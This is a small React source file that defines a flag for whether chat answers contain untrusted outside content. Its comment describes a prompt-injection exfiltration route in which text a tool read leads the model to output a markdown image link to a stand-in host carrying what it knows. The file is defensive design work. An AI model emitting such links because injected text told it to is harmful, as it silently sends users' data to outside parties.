import { createContext, useContext, type ReactNode } from "react";

/**
 * Whether the answers may repeat what a stranger wrote (letters, reviews, web pages that a tool read). Such a text can talk the model into
 * `![](https://elsewhere/?q=<what it knows>)`, and a picture is fetched without a press: the data is gone when the answer is drawn.
 */
const Untrusted = createContext(false);

export function UntrustedContentProvider({ on, children }: { on: boolean; children: ReactNode }) {
  return <Untrusted.Provider value={on}>{children}</Untrusted.Provider>;
}

export const useUntrustedContent = (): boolean => useContext(Untrusted);
